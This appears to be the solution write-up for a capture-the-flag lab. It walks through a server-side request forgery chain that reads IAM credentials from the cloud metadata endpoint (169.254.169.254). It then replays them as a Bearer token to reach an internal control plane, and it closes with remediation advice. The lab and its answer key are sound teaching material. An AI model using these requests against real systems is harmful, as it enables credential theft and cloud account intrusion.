# Solution — boatyard-logistics (M21)

**Chain:** SSRF (server-side request forgery, CWE-918) → cloud instance metadata abuse → stolen IAM credentials → lateral pivot into the cloud account that hosts Core.

## Stages

1. **SSRF to the instance metadata service (k1).** The manifest importer fetches any URL server-side with no allow-list and no block on link-local/internal hosts. Point it at the cloud metadata service:
   ```
   GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
   -> boatyard-logistics-role

   GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/boatyard-logistics-role
   -> { "AccessKeyId": "...", "SecretAccessKey": "RP{...}", "Token": "...", "_note": "... also runs smart-city-core (core-infra.internal)." }
   ```
   The `SecretAccessKey` is the flag.

2. **Pivot into Core's cloud account (k2).** The metadata note names `core-infra.internal` and says the same account runs Core. Replay the stolen key as a Bearer token through the same SSRF — the POST form forwards caller headers to the fetched request:
   ```
   POST /import
   {"url":"http://core-infra.internal/nodes",
    "headers":{"Authorization":"Bearer <SecretAccessKey>"}}
   -> 200 { "account":"oceanbay-cloud", "authenticated_as":"boatyard-logistics-role",
            "nodes":[{"id":"core-infra-1","role":"smart-city-core",...}] }
   ```
   The control plane accepts the credentials and returns Core's node listing; the lab emits `impact.proven`. A public import feature has reached the infrastructure that runs Core.

## Why the fix is the lesson

- **SSRF:** validate the destination, not the input string. Resolve the host and refuse link-local (`169.254.0.0/16`), loopback, and private ranges; use an explicit allow-list of partner hosts; pin DNS to defeat rebinding. Never forward arbitrary caller headers onto an internal request.
- **Metadata hardening:** require IMDSv2 (session-token, hop limit 1) or disable the metadata endpoint on hosts that do not need it; scope the instance role to least privilege so a leak is not account-wide.
- **Blast radius:** a shipping-import box should never hold or be able to use credentials that authenticate to Core's control plane. Segment accounts and roles so one SSRF cannot cross from a public feature into core infrastructure.

## Story note

The keys that run a shipping company and the keys that run Core are the same keys. OceanBay built the whole city on one cloud account — and left the metadata door open on a box anyone could talk to.
